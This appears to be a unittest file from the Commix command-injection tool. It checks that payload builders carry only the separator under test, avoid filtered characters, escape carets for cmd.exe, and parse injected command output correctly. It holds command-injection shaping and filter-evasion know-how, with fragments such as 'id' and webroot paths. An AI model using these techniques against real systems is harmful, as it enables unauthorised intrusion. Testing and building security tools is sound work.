#!/usr/bin/env python
# encoding: UTF-8

"""
This file is part of Commix Project (https://commixproject.com).
Copyright (c) 2014-2027 Anastasios Stasinopoulos (@ancst).

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation, either version 3 of the License, or
(at your option) any later version.

For more see the file 'readme/COPYING' for copying permission.
"""

import os
import sys
import shutil
import tempfile
import subprocess
import re
import inspect
import time
import importlib
import unittest

from tests._testutils import SEPARATORS, separators_in, stage as stage_exploitation
from src.utils import settings
from src.core.controller import checks
from src.core.parse import cmdline as menu

TECHNIQUES = ("results_based.rb_payloads", "time_based.tb_payloads", "file_based.fb_payloads",
              "tempfile_based.tfb_payloads", "boolean_based.bb_payloads")

"""
Builders that cannot write their shape with the separator under test alone. Empty, and meant to
stay that way: a payload measures something and then delays on the answer, and that is written as
one command - the delay scaled by the comparison itself - rather than as two chained by an
operator of their own. Nothing goes in here without a reason that says why its shape cannot.
"""
UNRESOLVED = set()

# Chains with '&&' under '&', its own family, and is sent only with a fallback that leaves it out.
WITHIN_ITS_FAMILY = set([("rb_payloads", "noglob")])

"""
A value for whatever the builder asks for, named the way the builders name it.
"""
def argument_for(name):
  if name in ("TAG", "tag"):
    return "MARKER"
  if name in ("cmd", "command"):
    return "echo Hello"
  if name.startswith("randv"):
    return "11"
  if name in ("timesec", "delay"):
    return 5
  if name == "http_request_method":
    return "GET"
  if name in ("OUTPUT_TEXTFILE", "filename"):
    return "out.txt"
  if name == "tags":
    return ["MARKER"]
  if name in ("condition", "expression"):
    return "1 -eq 1"
  if name == "operator":
    return "-eq"
  if name == "word":
    return "MARKER"
  if name == "qmarks":
    return 1
  return 1

"""
Every payload builder that takes the separator as its first argument.
"""
def builders():
  found = []
  for technique in TECHNIQUES:
    module = importlib.import_module("src.core.techniques." + technique)
    for name, function in inspect.getmembers(module, inspect.isfunction):
      if function.__module__ != module.__name__:
        continue
      parameters = list(inspect.signature(function).parameters)
      if parameters and parameters[0] == "separator":
        found.append((technique.split(".")[-1], name, function, parameters))
  return found

class QuotesOnlyWhereTheyAreLoadBearing(unittest.TestCase):
  """
  A '"' a filter strips is one the payload should not have carried without needing it.
  """
  def setUp(self):
    from src.core.techniques.boolean_based import bb_payloads
    self.bb_payloads = bb_payloads
    self._os = settings.TARGET_OS
    settings.TARGET_OS = settings.OS.UNIX

  def tearDown(self):
    settings.TARGET_OS = self._os

  def test_the_length_probe_carries_no_quote_at_all(self):
    payload = self.bb_payloads.decision(";", "ABCDEF", 6)
    self.assertNotIn('"', payload)

  def test_the_length_question_carries_no_quote_at_all(self):
    payload = self.bb_payloads.get_length(";", "echo ABCDEF", 6)
    self.assertNotIn('"', payload)

  def test_the_per_character_read_keeps_the_pattern_quoted(self):
    # Unquoted, the tail it strips is read as a pattern - a value carrying '*' would lose more
    # than the single character the chain is there to leave behind.
    payload = self.bb_payloads.get_char(";", "echo ABCDEF", 2, 65)
    self.assertIn('%"${', payload)

class PayloadSeparators(unittest.TestCase):
  """
  A payload exists to prove that one separator chains commands at the sink, so that is the only one
  it may carry - a target filtering some other operator would otherwise defeat a separator that
  works, and the separator is reported as not injectable.
  """
  def setUp(self):
    settings.TARGET_OS = settings.OS.UNIX
    settings.WHITESPACES = [settings.SINGLE_WHITESPACE]
    settings.TIME_RELATED_ATTACK = True
    # A builder that reads its answer back differently where nothing is rewriting the payload has
    # that branch swept too, rather than whichever one the state left behind happens to select.
    self._reading = (settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX,
                     settings.RESULTS_BASED_EXACT_OUTPUT, dict(settings.TAMPER_SCRIPTS))
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = settings.NESTING_SUBSTITUTION
    settings.RESULTS_BASED_EXACT_OUTPUT = True
    for name in settings.TAMPER_SCRIPTS:
      settings.TAMPER_SCRIPTS[name] = False

  def tearDown(self):
    (settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX,
     settings.RESULTS_BASED_EXACT_OUTPUT, scripts) = self._reading
    settings.TAMPER_SCRIPTS.update(scripts)

  # Builders that answer with nothing on a POSIX target, because that is not what they are for.
  INERT = ("windows_condition_check", "oracle_supported", "_supported", "_var_chain")

  def test_the_sweep_exercises_the_builders_it_found(self):
    """
    Counting what was found is not enough: a builder this cannot construct arguments for raises,
    is skipped, and takes its separators with it - so the sweep below would pass by never asking.
    """
    built, unexercised = 0, []
    for module_name, name, function, parameters in builders():
      answered = False
      for separator in SEPARATORS:
        try:
          payload = function(separator, *[argument_for(_) for _ in parameters[1:]])
        except Exception:
          continue
        if isinstance(payload, str) and payload.strip():
          answered, built = True, built + 1
      if not answered and name not in self.INERT:
        unexercised.append(module_name + "." + name)
    self.assertEqual([], unexercised)
    self.assertGreater(built, 100)

  def test_no_builder_carries_a_separator_it_is_not_proving(self):
    offenders = []
    for module_name, name, function, parameters in builders():
      if (module_name, name) in UNRESOLVED or (module_name, name) in WITHIN_ITS_FAMILY:
        continue
      for separator in SEPARATORS:
        try:
          payload = function(separator, *[argument_for(_) for _ in parameters[1:]])
        except Exception:
          continue
        if not isinstance(payload, str):
          continue
        counted = separators_in(payload)
        added = sorted(_ for _ in counted if counted[_] and _ != separator)
        if added:
          offenders.append(module_name + "." + name + " adds " +
                           ",".join(repr(_) for _ in added) + " under " + repr(separator))
    self.assertEqual([], offenders)

  def test_every_separator_is_still_asked_through_a_substitution_that_does_not_nest(self):
    """
    A separator the target carries is one the run has to be able to find the injection through, so
    an empty payload here is that separator going untested and the finding being missed outright.
    The pipe writes the marker out literally and counts it in a single substitution, which holds no
    second one - so backticks express it just as well as '$( )' does.
    """
    from src.core.techniques.time_based import tb_payloads
    for substitution in (settings.NESTING_SUBSTITUTION,
                         (settings.BACKTICK_SUBSTITUTION, settings.BACKTICK_SUBSTITUTION)):
      settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = substitution
      try:
        for separator in (";", "&", "|", "&&", "||", settings.END_LINE.LF):
          payload = tb_payloads.decision(separator, "MARKER", 6, 5, "GET")
          self.assertTrue(payload, "under " + repr(settings.CMD_SUB_PREFIX) +
                          " the separator " + repr(separator) + " is asked nothing at all")
          # The count the pipe takes is written in whichever substitution the run is using.
          if separator in ("|", "||"):
            self.assertIn(settings.CMD_SUB_PREFIX + "printf", payload)
      finally:
        settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = settings.NESTING_SUBSTITUTION

  def test_the_unresolved_list_names_builders_that_exist(self):
    known = set((module_name, name) for module_name, name, _, _ in builders())
    self.assertEqual(set(), UNRESOLVED - known)

  def test_the_unresolved_list_holds_nothing_already_compliant(self):
    # A builder that has been written clean must come off the list, or it stops being checked.
    still_offending = set()
    for module_name, name, function, parameters in builders():
      if (module_name, name) not in UNRESOLVED:
        continue
      for separator in SEPARATORS:
        try:
          payload = function(separator, *[argument_for(_) for _ in parameters[1:]])
        except Exception:
          continue
        if not isinstance(payload, str):
          continue
        counted = separators_in(payload)
        if any(counted[_] and _ != separator for _ in counted):
          still_offending.add((module_name, name))
    self.assertEqual(UNRESOLVED, still_offending)

class OutOfBandTransports(unittest.TestCase):
  """
  What answering over a client says, and what it does not.
  """
  def test_a_client_both_platforms_carry_says_nothing_about_which(self):
    """
    Read as an answer to "which operating system", the probe asked first settles it - and a POSIX
    target taken for a Windows one is sent cmd.exe payloads for the rest of the run, with its own
    tamper scripts skipped for needing a POSIX shell.
    """
    from src.core.techniques.oob import oob_payloads
    shared = set(oob_payloads.UNIX_TRANSPORTS) & set(oob_payloads.WINDOWS_TRANSPORTS)
    self.assertTrue(shared, "the lists share nothing, so this guard is checking an empty set")
    for transport in sorted(shared):
      self.assertFalse(oob_payloads.transport_identifies_os(transport),
                       repr(transport) + " is on both platforms and cannot say which answered")

  def test_a_client_only_one_of_them_carries_does(self):
    from src.core.techniques.oob import oob_payloads
    exclusive = set(oob_payloads.UNIX_TRANSPORTS) ^ set(oob_payloads.WINDOWS_TRANSPORTS)
    for transport in sorted(exclusive):
      self.assertTrue(oob_payloads.transport_identifies_os(transport))

  def test_each_platform_keeps_a_client_of_its_own(self):
    """
    The guard above is only useful while each list still holds something the other does not - a
    Windows target is identified by 'powershell' answering and by nothing else, and no target here
    can show that, so it is held to here instead.
    """
    from src.core.techniques.oob import oob_payloads
    windows_only = set(oob_payloads.WINDOWS_TRANSPORTS) - set(oob_payloads.UNIX_TRANSPORTS)
    unix_only = set(oob_payloads.UNIX_TRANSPORTS) - set(oob_payloads.WINDOWS_TRANSPORTS)
    self.assertTrue(windows_only, "nothing identifies a Windows target any more")
    self.assertTrue(unix_only, "nothing identifies a POSIX target any more")
    for transport in windows_only | unix_only:
      self.assertTrue(oob_payloads.transport_identifies_os(transport))

class NoTechniqueNamesTheTradedPrinter(unittest.TestCase):
  """
  Trading 'printf' for 'echo' is a statement about the target: it refuses that name. A builder that
  writes it anyway sends a payload that cannot run, and the one that did was reached only where the
  substitution in use could not hold another - a branch no boundary takes until it does.

  Asked of every technique over every boundary and both substitutions, rather than of the branches
  anyone thought to look at.
  """
  def setUp(self):
    self._state = (settings.PRINT_WITH_ECHO, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX,
                   settings.EXPLOITATION_PHASE)

  def tearDown(self):
    (settings.PRINT_WITH_ECHO, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX,
     settings.EXPLOITATION_PHASE) = self._state

  def test_not_one_of_them_writes_the_name_the_run_traded_away(self):
    from src.core.techniques.boolean_based import bb_payloads
    from src.core.techniques.time_based import tb_payloads
    from src.core.techniques.tempfile_based import tfb_payloads
    from src.core.techniques.file_based import fb_payloads
    builders = (
      ("boolean", lambda separator: bb_payloads.get_char(separator, "id", 2, 100)),
      ("boolean length", lambda separator: bb_payloads.get_length(separator, "id", 5)),
      ("time-based", lambda separator: tb_payloads.get_char(separator, "id", 2, 100, 5, "GET")),
      ("time-based length", lambda separator: tb_payloads.get_length(separator, "id", 5, 5, "GET")),
      ("tempfile", lambda separator: tfb_payloads.get_char(separator, "/tmp/f", 2, 100, 5, "GET")),
      ("file-based", lambda separator: fb_payloads.cmd_execution(separator, "id", "/var/www/html/x")),
    )
    named = []
    for nesting in ("$(", "`"):
      for separator in (";", "&", "&&", "|", settings.END_LINE.LF):
        for label, build in builders:
          stage_exploitation(separator)
          settings.PRINT_WITH_ECHO = True
          settings.EXPLOITATION_PHASE = True
          settings.CMD_SUB_PREFIX = nesting
          settings.CMD_SUB_SUFFIX = ")" if nesting == "$(" else "`"
          try:
            built = build(separator)
          except Exception:
            continue
          if built and "printf" in built:
            named.append(label + " on " + repr(separator) + " with " + nesting)
    self.assertEqual([], named, "names the traded printer: " + ", ".join(named))

class AByteNamedWhereTheBoundaryHoldsIt(unittest.TestCase):
  """
  A boundary that chains on nothing puts one substitution inside another, and where the substitution
  in use cannot hold a second the payload holds the output in a variable instead. The byte is then
  there to be named, so the comparison names it rather than reading an ordinal 'printf' would have
  to spell - which is the one name a run that traded the printer away cannot write.
  """
  def setUp(self):
    self._state = (settings.PRINT_WITH_ECHO, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX)

  def tearDown(self):
    settings.PRINT_WITH_ECHO, settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = self._state

  def _built(self, separator, echo):
    from src.core.techniques.time_based import tb_payloads
    stage_exploitation(separator)
    settings.PRINT_WITH_ECHO = echo
    settings.EXPLOITATION_PHASE = True
    # Backticks, which cannot hold a second substitution - the branch these boundaries then take.
    settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = "`", "`"
    return tb_payloads.get_char(separator, "id", 2, 100, 5, "GET")

  def test_the_printer_the_run_traded_away_is_not_named(self):
    for separator in ("&", "&&"):
      built = self._built(separator, echo=True)
      self.assertTrue(built, separator)
      self.assertNotIn("printf", built, "under " + repr(separator))
      self.assertIn("expr", built, "under " + repr(separator))

  def test_the_ordinal_is_kept_where_the_printer_can_read_one(self):
    for separator in ("&", "&&"):
      self.assertIn("printf", self._built(separator, echo=False), "under " + repr(separator))

class AByteAskedForAsOneOfASet(unittest.TestCase):
  """
  A pipe keeps no variable to hold the output, so the reading has to be one expression - and where
  the printer the run settled on cannot read an ordinal, that expression names no printer, opens no
  second pipe and writes no '-'. 'expr' answers how far a match ran, so a match that skips to the
  byte and asks for a set answers with the position where the byte is one of them.
  """
  def setUp(self):
    self._state = (settings.PRINT_WITH_ECHO, list(settings.MULTI_ENCODED_PAYLOAD))

  def tearDown(self):
    settings.PRINT_WITH_ECHO, settings.MULTI_ENCODED_PAYLOAD = self._state

  def _built(self, echo):
    from src.core.techniques.boolean_based import bb_payloads
    from src.core.techniques.time_based import tb_payloads
    stage_exploitation("|")
    settings.PRINT_WITH_ECHO = echo
    settings.EXPLOITATION_PHASE = True
    return (bb_payloads.get_char("|", "id", 2, 100),
            tb_payloads.get_char("|", "id", 2, 100, 5, "GET"))

  def test_the_reading_names_no_printer_and_no_second_pipe(self):
    for built in self._built(echo=True):
      self.assertNotIn("printf", built)
      self.assertNotIn("od ", built)
      # No separator but the one the boundary proved - a '||' being that same one, doubled.
      for other in (";", "&", settings.END_LINE.LF):
        self.assertNotIn(other, built, "introduces " + repr(other))

  def test_the_set_is_written_out_rather_than_as_a_range(self):
    from src.core.controller import checks
    settings.PRINT_WITH_ECHO = True
    settings.MULTI_ENCODED_PAYLOAD = [settings.DASHLESS_TAMPER]
    matched, expected = checks.byte_in_class("$(id)", 2, checks.generate_char_pool(2))
    self.assertNotIn("-", matched)
    self.assertEqual("3", expected)

  def test_the_ordinal_is_kept_where_the_printer_can_read_one(self):
    for built in self._built(echo=False):
      self.assertIn("od ", built)

class AnInterpreterKeptFromItsOption(unittest.TestCase):
  """
  An alternative interpreter is handed its program by '-c', which is the one thing a run keeping a
  '-' out of its payloads cannot write. Feeding the program on standard input needs a pipe, so it is
  written where a pipe is what the target was shown to accept and nowhere else - a payload reaching
  for a second separator would be asking for a character nothing proved.
  """
  def setUp(self):
    self._state = (list(settings.MULTI_ENCODED_PAYLOAD), settings.PRINT_WITH_ECHO)

  def tearDown(self):
    settings.MULTI_ENCODED_PAYLOAD, settings.PRINT_WITH_ECHO = self._state

  def _built(self, separator, scripts=(settings.DASHLESS_TAMPER,)):
    from src.core.techniques.time_based import tb_payloads
    stage_exploitation(separator)
    settings.MULTI_ENCODED_PAYLOAD = list(scripts)
    settings.EXPLOITATION_PHASE = True
    return tb_payloads._py_length_expr("id"), tb_payloads._py_ordinal_expr("id", 2)

  def test_a_proven_pipe_carries_the_program_without_the_option(self):
    for printer in (False, True):
      settings.PRINT_WITH_ECHO = printer
      for built in self._built("|"):
        self.assertNotIn("-", built, "with echo" if printer else "with printf")
        self.assertNotIn("sys.argv[1]", built)
        self.assertIn(settings.RANDOM_VAR_GENERATOR + "=", built)

  def test_a_separator_that_is_not_a_pipe_keeps_the_option(self):
    for built in self._built(";"):
      self.assertIn(" -c ", built)
      self.assertIn("sys.argv[1]", built)

  def test_a_run_not_keeping_a_dash_out_is_left_as_it_was(self):
    for built in self._built("|", scripts=()):
      self.assertIn(" -c ", built)

class EvalStatementTerminators(unittest.TestCase):
  """
  Where a payload that carries no separator is allowed to end a statement.
  """
  def test_no_grammar_ends_a_statement_it_never_started(self):
    """
    Without a separator the payload goes where one value is read from - inside PHP's '{${ }}' it is
    the name of a variable - and a terminator there ends a statement that was never started, which
    the interpreter refuses outright. That is what kept every level-1 PHP eval payload malformed.
    """
    from src.core import eval as _eval
    for language in sorted(_eval.supported()):
      grammar = _eval.grammar(language)
      statement = grammar.print_statement("", ["echo MARKER"])
      terminator = getattr(grammar, "TERMINATOR", "")
      if terminator:
        self.assertFalse(statement.endswith(terminator),
                         language + " ends a statement the boundary never started: " + repr(statement))

class AwkExpressions(unittest.TestCase):
  """
  The measurements a payload makes when it cannot carry a variable from one command to the next.
  Each is handed to awk as an argument, so none of them needs a pipe - and each program is written
  so that it needs no separator of its own either.
  """
  def _programs(self):
    from src.core.techniques.time_based import tb_payloads
    from src.core.techniques.tempfile_based import tfb_payloads
    from src.core.techniques.results_based import rb_payloads
    return {
      "length": tb_payloads._length_arg_expr("WORD"),
      "ordinal": tb_payloads._ordinal_arg_expr("WORD", 3),
      "single line": rb_payloads.single_line_output("WORD"),
    }

  def test_none_of_them_pipes(self):
    # A pipe is what each of these exists to avoid; 'wc', 'rev' and 'tr' all read one.
    for name, program in self._programs().items():
      self.assertNotIn("|", program, name + " reaches for a pipe")

  def test_none_of_them_chains(self):
    for name, program in self._programs().items():
      for operator in ("&&", "||", "&", ";"):
        self.assertNotIn(operator, program, name + " carries " + repr(operator))

  def test_no_awk_program_holds_a_space_inside_its_own_quotes(self):
    """
    A space there is text to awk and a separator to the substitution that rewrites whitespace, so
    a run with a space2* script would rewrite the program itself into something awk cannot read.
    """
    for name, program in self._programs().items():
      # Only awk's own program, since the ordinal carries a lone quote of printf's beside it.
      programs = re.findall(r"awk[^']*'([^']*)'", program)
      self.assertTrue(programs, name + " has no awk program to check")
      for part in programs:
        self.assertNotIn(" ", part, name + " holds a space inside its quotes")

class TheCreatedFileIsReadAsTheCommandWroteIt(unittest.TestCase):
  """
  The bytes are read off this file one ordinal at a time, and an ordinal is the same number whether
  the byte is a newline or a letter - which the delay-based technique's reading of the same kind
  already relies on. Joined into one line before it was read, an output of several lines came back
  a paragraph, and one trailing whitespace character was taken off every output to drop the space
  that joining left where the last newline had been.
  """
  def _read(self):
    from src.core.techniques.tempfile_based import tfb_payloads
    return tfb_payloads.file_text("/tmp/o.txt")

  def test_the_file_is_read_whole_rather_than_joined_into_a_line(self):
    read = self._read()
    self.assertNotIn("tr ", read)
    self.assertNotIn("awk", read)
    self.assertTrue(read.endswith("/tmp/o.txt"), read)

  def test_the_read_needs_no_pipe_and_no_separator_of_its_own(self):
    read = self._read()
    self.assertNotIn("|", read)
    for operator in ("&&", "||", "&", ";"):
      self.assertNotIn(operator, read, "the read carries " + repr(operator))

  def test_nothing_is_taken_off_what_the_command_printed(self):
    from src.core.techniques.tempfile_based import tfb_payloads
    # A substitution has already dropped the newlines the output ended with by this point, so a
    # trailing character removed here is one the command printed.
    self.assertNotIn("%[[:space:]]", tfb_payloads.output_text())
    self.assertIn(settings.RANDOM_VAR_GENERATOR, tfb_payloads.output_text())

class ACaretReachesACmdExeAsTheCharacterItIs(unittest.TestCase):
  """
  cmd.exe takes a '^' for its own escape and drops it, so a command carrying one ran without it and
  the shorter answer was reported as the command's own - 'echo a^b' came back as 'ab'. Measured
  against a cmd.exe: one doubling is exactly what a single pass of its unescaping takes off.
  """
  def setUp(self):
    self._tampers = dict(settings.TAMPER_SCRIPTS)
    for name in settings.TAMPER_SCRIPTS:
      settings.TAMPER_SCRIPTS[name] = False
    self._os = settings.TARGET_OS
    settings.TARGET_OS = settings.OS.WINDOWS

  def tearDown(self):
    settings.TAMPER_SCRIPTS.update(self._tampers)
    settings.TARGET_OS = self._os

  def test_a_caret_is_doubled(self):
    self.assertEqual("echo a^^b", checks.caret_escaped("echo a^b"))

  def test_every_caret_is(self):
    self.assertEqual("a^^b^^c", checks.caret_escaped("a^b^c"))

  def test_a_command_carrying_none_is_untouched(self):
    self.assertEqual("echo ab", checks.caret_escaped("echo ab"))

  def test_the_payload_carries_the_doubled_form(self):
    from src.core.techniques.results_based import rb_payloads
    self.assertIn("echo a^^b", rb_payloads.cmd_execution("|", "TAG", "echo a^b"))

  def test_the_unconditional_payload_runs_the_command_as_written(self):
    # Not nested in a 'for /f' clause, so one parse only: a doubled caret would print two.
    from src.core.techniques.results_based import rb_payloads
    payload = rb_payloads.cmd_execution("&", "TAG", "echo a^b")
    self.assertIn("&echo a^b&", payload)
    self.assertNotIn("for /f", payload)

  def test_the_tempfile_payload_quotes_the_command_and_doubles_it(self):
    """
    Unquoted, no number of carets brought one back - one, two, three and four each arrived as none
    against a cmd.exe, while the quoted form carries a doubled one as the character it was.
    """
    from src.core.techniques.tempfile_based import tfb_payloads
    built = tfb_payloads.cmd_execution_alter_interpreter("&", "echo a^b", 6, "OUT.txt", 5, "GET")
    self.assertIn("'cmd /c \"echo a^^b\"'", built)

  def test_a_script_spelling_the_payload_in_carets_is_left_to_do_it(self):
    # That one collapses a double back to a single, which would undo this and leave the command
    # shorter than it was written.
    settings.TAMPER_SCRIPTS["caret"] = True
    self.assertEqual("echo a^b", checks.caret_escaped("echo a^b"))

class ThePaddingIsTakenOffOnceAndOnlyOnce(unittest.TestCase):
  """
  The space the Windows interpreter payload writes either side of its output is removed where that
  payload's own shape is known, which is the reading itself. The privilege check used to undo it a
  second time, and the space it took the second time was the command's own: an answer of ' X ' came
  back as 'X', and only a user id having no padding of its own kept it from being noticed.
  """
  def test_the_privilege_check_does_not_trim_the_answer_again(self):
    root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    with open(os.path.join(root, "src", "core", "controller", "enumeration.py")) as handle:
      source = handle.read()
    start = source.index("def check_current_user_privs(")
    body = source[start:source.index("\ndef ", start)]
    for trimming in (".strip()", ".rstrip()", ".lstrip()"):
      self.assertNotIn(trimming, body, "the answer is trimmed again by " + trimming)

class AWindowsInterpretersOutputKeepsItsOwnEdges(unittest.TestCase):
  """
  The payload hands 'write-host' the markers and the command as separate arguments, and it joins
  them with a single space each - so one space either side of the output is the payload's own and
  everything else is the command's. Stripped of whitespace instead, an output that was indented, or
  padded, or was whitespace altogether came back without the part of it that said so.
  """
  TAG = "WWWWWW"

  def setUp(self):
    self._state = (settings.TARGET_OS, menu.options.interpreter)
    settings.TARGET_OS = settings.OS.WINDOWS
    menu.options.interpreter = "python"

  def tearDown(self):
    settings.TARGET_OS, menu.options.interpreter = self._state

  def _read(self, output):
    from src.core.controller import injector
    # What 'write-host TAGTAG $(cmd /c ...) TAGTAG' leaves on the page.
    page = "junk" + self.TAG + self.TAG + " " + output + " " + self.TAG + self.TAG + "junk"
    class served(object):
      def read(self, *args, **kwargs):
        return page.encode(settings.DEFAULT_CODEC)
      def info(self):
        return {}
      def getcode(self):
        return 200
    found = injector.injection_results(served(), self.TAG, "cmd",
                                       settings.INJECTION_TECHNIQUE.RESULTS_BASED, "url", None, 1)
    return "".join(str(part) for part in found)

  def test_an_ordinary_output_loses_the_padding_and_nothing_else(self):
    self.assertEqual("X", self._read("X"))

  def test_the_whitespace_the_output_begins_and_ends_with_is_kept(self):
    self.assertEqual("\t   \t\t\tX\t\t\t\t\t\t\t", self._read("\t   \t\t\tX\t\t\t\t\t\t\t"))

  def test_an_output_that_is_only_whitespace_is_not_read_as_an_empty_one(self):
    self.assertEqual("   ", self._read("   "))

  def test_an_output_padded_with_spaces_keeps_them(self):
    self.assertEqual(" X ", self._read(" X "))

class AnEvaluatedCommandsOutputIsReadAsItWasPrinted(unittest.TestCase):
  """
  The payload prints its markers with 'echo', so each of them ends with a line break and what sits
  between the two pairs is one of those breaks followed by the output. Read as the text between two
  breaks instead, an output that did not end with one of its own was answered with nothing at all.
  """
  TAG = "QQQQQQ"

  def _page(self, output):
    # Exactly what 'print(`echo TAG`.`echo TAG`.`cmd`.`echo TAG`.`echo TAG`)' leaves on the page.
    marker = self.TAG + "\n" + self.TAG + "\n"
    return "Hello, " + marker + output + marker + "!"

  def _read(self, output):
    from src.core.controller import injector
    page = self._page(output)
    class served(object):
      def read(self, *args, **kwargs):
        return page.encode(settings.DEFAULT_CODEC)
      def info(self):
        return {}
      def getcode(self):
        return 200
    return injector.injection_results(served(), self.TAG, "cmd",
                                      settings.INJECTION_TECHNIQUE.DYNAMIC_CODE, "url", None, 1)

  def test_an_output_that_ends_with_a_break_is_answered(self):
    self.assertEqual("AB", self._read("AB\n"))

  def test_an_output_that_ends_without_one_is_answered_too(self):
    # 'printf', 'echo -n', or any program that does not end on a break - reported as a command that
    # returned no output, for want of a second break to match.
    self.assertEqual("AB", self._read("AB"))

  def test_the_whitespace_the_output_begins_and_ends_with_is_kept(self):
    self.assertEqual("\t AB \t", self._read("\t AB \t\n"))
    self.assertEqual("\t AB \t", self._read("\t AB \t"))

  def test_an_output_that_is_only_whitespace_is_not_read_as_an_empty_one(self):
    self.assertEqual("   ", self._read("   "))

  def test_the_line_breaks_inside_it_stay_where_they_are(self):
    self.assertEqual("a\nb", self._read("a\nb\n"))

  def test_a_last_line_with_no_break_after_it_is_still_a_line(self):
    self.assertEqual("a\nb", self._read("a\nb"))

  def test_the_breaks_it_ends_with_come_off_the_way_a_substitution_drops_them(self):
    self.assertEqual("a\nb", self._read("a\nb\n\n\n"))

  def test_a_carriage_return_is_not_read_as_a_newline(self):
    # A byte the command printed, marked as the same thing a newline is marked as: 'a\rb' came
    # back as 'a\nb'.
    self.assertEqual("a\rb", self._read("a\rb\n"))
    self.assertEqual("a\rb", self._read("a\rb"))

  def test_a_windows_break_at_the_end_leaves_its_carriage_return_behind(self):
    # A substitution drops the newlines an output ends with and stops at the first byte that is not
    # one. Marked as the single break a CRLF is, a trailing one was taken off whole instead and the
    # carriage return went with it: 'a\r\nb\r\n' came back as 'a\r\nb'.
    self.assertEqual("a\r\nb\r", self._read("a\r\nb\r\n"))
    self.assertEqual("a\r\n\r", self._read("a\r\n\r\n"))
    self.assertEqual("a\r", self._read("a\r\n\n\n"))
    self.assertEqual("a\n\r", self._read("a\n\r\n"))

  def test_a_windows_line_break_is_one_break_rather_than_two(self):
    self.assertEqual("a\r\nb", self._read("a\r\nb\n"))

  def test_a_carriage_return_at_the_end_ends_no_line_so_it_stays(self):
    self.assertEqual("ab\r", self._read("ab\r"))

  def test_a_page_whose_own_breaks_are_windows_ones_is_still_read(self):
    from src.core.controller import injector
    marker = self.TAG + "\r\n" + self.TAG + "\r\n"
    page = "Hello, " + marker + "A\tB" + marker + "!"
    class served(object):
      def read(self, *args, **kwargs):
        return page.encode(settings.DEFAULT_CODEC)
      def info(self):
        return {}
      def getcode(self):
        return 200
    self.assertEqual("A\tB", injector.injection_results(served(), self.TAG, "cmd",
                     settings.INJECTION_TECHNIQUE.DYNAMIC_CODE, "url", None, 1))

  def test_a_page_the_markers_are_not_on_answers_nothing(self):
    from src.core.controller import injector
    class served(object):
      def read(self, *args, **kwargs):
        return b"Hello, commix!"
      def info(self):
        return {}
      def getcode(self):
        return 200
    self.assertEqual("", injector.injection_results(served(), self.TAG, "cmd",
                     settings.INJECTION_TECHNIQUE.DYNAMIC_CODE, "url", None, 1))

class TheOutputsOwnLineBreaksComeBackWithIt(unittest.TestCase):
  """
  A sink handing back only the last line of what it ran - which most of them do, PHP's 'exec()'
  among them - answers with nothing at all where a break of the output's own went out. So the
  breaks travel marked rather than as themselves, and are put back once what is between the markers
  has been taken: the reading stays one line on the wire, and a list comes back a list.
  """
  def setUp(self):
    self._os = settings.TARGET_OS
    settings.TARGET_OS = settings.OS.UNIX

  def tearDown(self):
    settings.TARGET_OS = self._os

  def test_the_markers_are_letters_a_shell_a_page_and_awk_all_hand_back_unchanged(self):
    for marker in (settings.RESULTS_BASED_LF_MARKER, settings.RESULTS_BASED_CR_MARKER):
      self.assertTrue(marker.isalpha() and marker.isupper(), repr(marker))

  def test_a_break_is_not_told_apart_from_a_return(self):
    self.assertNotEqual(settings.RESULTS_BASED_LF_MARKER, settings.RESULTS_BASED_CR_MARKER)

  def test_the_single_line_reading_marks_a_break_rather_than_spacing_it(self):
    from src.core.techniques.results_based import rb_payloads
    program = rb_payloads.single_line_output("WORD")
    self.assertIn(settings.RESULTS_BASED_LF_MARKER, program)
    self.assertIn(settings.RESULTS_BASED_CR_MARKER, program)

  def test_the_interpreter_marks_them_too_and_writes_the_bytes_it_was_handed(self):
    from src.core.techniques.results_based import rb_payloads
    payload = rb_payloads.cmd_execution_alter_interpreter(";", "TAG", "id")
    self.assertIn(settings.RESULTS_BASED_LF_MARKER, payload)
    self.assertIn(settings.RESULTS_BASED_CR_MARKER, payload)
    # Printed as text instead, a target whose locale is the ASCII one answered an output that was
    # not ASCII with an encoding error and nothing else.
    self.assertIn("sys.stdout.buffer.write", payload)
    self.assertNotIn("print(", payload)

  def test_what_was_marked_is_a_break_again_by_the_time_it_is_read(self):
    from src.core.controller import injector
    body = ("TAGTAG" + "a" + settings.RESULTS_BASED_CR_MARKER + "b" +
            settings.RESULTS_BASED_LF_MARKER + "c" + "TAGTAG")
    class served(object):
      def read(self, *args, **kwargs):
        return body.encode(settings.DEFAULT_CODEC)
      def info(self):
        return {}
      def getcode(self):
        return 200
    self.assertEqual(["a\rb\nc"], injector.injection_results(
      served(), "TAG", "id", settings.INJECTION_TECHNIQUE.RESULTS_BASED, "url", None, 1))

class AWindowsAnswerKeepsItsLineBreaks(unittest.TestCase):
  """
  A cmd.exe answer is the command's output between two markers, the line breaks and blank lines
  of it as they came. Only the one break the command ends its last line with is not part of the
  output, and it is taken off the answer - a single line comes back as the line it was.
  """
  TAG = "QQQQQQ"

  def setUp(self):
    self.saved_os = settings.TARGET_OS
    settings.TARGET_OS = settings.OS.WINDOWS

  def tearDown(self):
    settings.TARGET_OS = self.saved_os

  def _read(self, printed):
    from src.core.controller import injector
    body = "<pre>" + self.TAG + self.TAG + printed + self.TAG + self.TAG + "</pre>"
    class served(object):
      def read(self, *args, **kwargs):
        return body.encode(settings.DEFAULT_CODEC)
      def info(self):
        return {}
      def getcode(self):
        return 200
    found = injector.injection_results(served(), self.TAG, "dir",
                                       settings.INJECTION_TECHNIQUE.RESULTS_BASED, "url", None, 1)
    return found[0] if found else found

  def test_a_listing_keeps_its_line_breaks_and_its_blank_lines(self):
    self.assertEqual("Volume\n\nDirectory\n\n3 files", self._read("Volume\n\nDirectory\n\n3 files\n"))

  def test_a_single_line_comes_back_without_the_break_the_command_ended_with(self):
